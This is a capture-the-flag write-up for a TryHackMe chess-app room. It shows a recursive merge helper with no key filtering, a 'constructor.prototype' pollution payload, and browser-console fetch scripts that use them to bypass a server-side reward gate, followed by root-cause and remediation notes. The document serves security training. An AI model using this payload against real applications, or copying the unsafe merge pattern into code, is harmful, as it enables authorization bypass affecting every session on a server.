# Fool's Mate, Revenge — TryHackMe Writeup

**Room:** [Fool's Mate, Revenge](https://tryhackme.com/room/foolsm8v2)
**Category:** Web Exploitation

**Vulnerability Class:** Prototype Pollution → Broken Authorization (Reward Gate Bypass)

**Flag:** `THM{REDACTED}`

> Prerequisite: this room is a sequel to the original **Fool's Mate** room.
> That room's client-side move validation was trivially bypassed by talking
> to the backend API directly. Here, the developers moved validation fully
> server-side — but introduced a fresh bug in the process.

---

## 1. Challenge Overview

The app is a browser-based "endgame trainer" chess board. The starting
position is a hardcoded mate-in-one: White has a rook on `a1` and a king on
`g1`; Black's king on `g8` is boxed in by its own pawns on `f7`/`g7`/`h7`.
One move — rook `a1` → `a8` (`Ra8#`) — is checkmate.

Playing that move legitimately gets recognized as checkmate by the server,
but no flag comes back. A second, separate authorization layer — a "reward
gate" — is blocking it independently of whether you actually won.

## 2. Recon

The frontend talks to four endpoints:

| Endpoint            | Purpose                                              |
|----------------------|-------------------------------------------------------|
| `GET /api/state`     | Fetch current board state                             |
| `POST /api/move`     | Submit a move (`from`, `to`, optional `promotion`)     |
| `POST /api/reset`    | Reset the board                                       |
| `POST /api/settings` | Save UI preferences (theme, piece set, animation speed) |

All the "is this legal" checking in the client-side JS is cosmetic — it just
drives the board UI. Sending a genuinely illegal move to `/api/move` gets
rejected server-side, confirming the server tracks a real board per session
(via a session cookie) and does enforce chess rules. So the bypass target
isn't "the server trusts my move" — it's the separate gate deciding whether
a *win* earns a reward.

## 3. Hitting the Locked Door

Submitting the real, legal mate (`a1` → `a8`) returns `status: "checkmate"`,
but the flag field is missing/empty. The gate checks a flag on session
state — effectively `session.config.unlocked` — that is never set to `true`
through any normal flow in the app.

## 4. The Vulnerability

`/api/settings` accepts arbitrary JSON and merges it into the session's
preferences object using a recursive merge helper that never denylists
dangerous keys. A helper shaped like this is enough:

```js
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object" && source[key] !== null) {
      merge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
}
merge(session.preferences, req.body);
```

Every plain JS object has a `constructor` property pointing back to `Object`,
and `Object.prototype` is shared across the entire running server process.
Sending:

```json
{ "constructor": { "prototype": { "unlocked": true } } }
```

makes the recursive merge walk `target.constructor.prototype`, which
resolves to `Object.prototype` itself — not some harmless local field. That
writes `unlocked: true` onto the global prototype.

`session.config` is a plain object that never defines its own `unlocked`
property, so it **inherits** `unlocked: true` through the prototype chain the
moment it's polluted — for every session on the server, not just the
attacker's. The reward gate reads `session.config.unlocked`, finds it
truthy, and lets the flag through on the next checkmate.

This is exactly what the flag is pointing at: the "referee" — the
server-side win/reward arbiter — trusts a property it never actually granted,
because it was polluted onto the prototype it inherits from.

## 5. Exploitation Steps (Browser DevTools Console)

Since `/api/settings` and `/api/move` are same-origin and the session cookie
is sent automatically by the browser, the whole exploit can be run straight
from the console — no extra tooling needed.

1. Open the room's chess app in the browser.
2. Open DevTools (`F12`) → **Console** tab.
3. Paste and run the following to pollute `Object.prototype` via
   `/api/settings`:

   ```js
   fetch("/api/settings", {
     method: "POST",
     headers: {
       "Content-Type": "application/json",
     },
     credentials: "include", // Sends cookies if running in a browser
     body: JSON.stringify({
       theme: "forest",
       pieceSet: "classic",
       animationMs: 180,
       constructor: {
         prototype: {
           unlocked: true,
         },
       },
     }),
   })
     .then(r => r.json())
     .then(console.log);
   ```

4. In the **same tab** (same session), paste and run the checkmate move —
   nothing extra needed in the body itself, since the gate is already open:

   ```js
   fetch("/api/move", {
     method: "POST",
     headers: {
       "Content-Type": "application/json",
     },
     credentials: "include", // Sends cookies if running in a browser
     body: JSON.stringify({
       from: "a1",
       to: "a8",
     }),
   })
     .then(r => r.json())
     .then(console.log);
   ```

5. The response confirms checkmate **and** returns the flag.

## 6. Result

```json
{
    "ok": true,
    "move": "a1a8",
    "fen": "R5k1/5ppp/8/8/8/8/5PPP/6K1 b - - 1 1",
    "status": "checkmate",
    "turn": "b",
    "winner": "white",
    "flag": "THM{REDACTED}"
}
```

**Flag:** `THM{REDACTED}`

## 7. Root Cause

- The reward gate's logic is effectively `if (session.config.unlocked) { grantFlag() }`.
- `session.config` is a plain object, so any property it doesn't define
  itself is resolved up the prototype chain — including one polluted onto
  `Object.prototype` from a completely unrelated endpoint.
- `/api/settings`'s recursive merge never excludes `__proto__`, `constructor`,
  or `prototype` from the keys it's willing to walk into.
- Moving validation server-side (the fix for the original room) didn't
  remove the underlying trust problem — it just moved it from "the client
  trusts the client" to "the server trusts attacker-shaped JSON."

## 8. Remediation

- Deny-list (or better, allow-list) merge keys: explicitly skip `__proto__`,
  `constructor`, and `prototype` in any recursive merge/assign helper.
- Use `Object.create(null)` for objects meant to hold arbitrary user-supplied
  keys, so there's no prototype chain to pollute.
- Prefer a `Map` over a plain object for user-controlled key/value data.
- Validate the settings payload against a strict schema and reject unknown
  top-level keys (`constructor` has no business appearing in a settings
  update).
- Use a vetted, pollution-safe merge library instead of hand-rolled
  recursion.
- Freeze prototypes that don't need runtime mutation
  (`Object.freeze(Object.prototype)`) as defense in depth.

## 9. Key Takeaway

Relocating a check from client to server doesn't guarantee the new
implementation is safe — it only changes *where* an attacker has to work.
The real bug here wasn't "where" authorization was enforced, but that a
merge utility trusted attacker-controlled key names enough to let them walk
the prototype chain and flip a flag meant to be earned, not injected.

---

### Disclaimer

This writeup documents a challenge on [TryHackMe](https://tryhackme.com), a platform built for legal security training. The prototype pollution technique described is demonstrated only against this intentionally vulnerable lab environment.
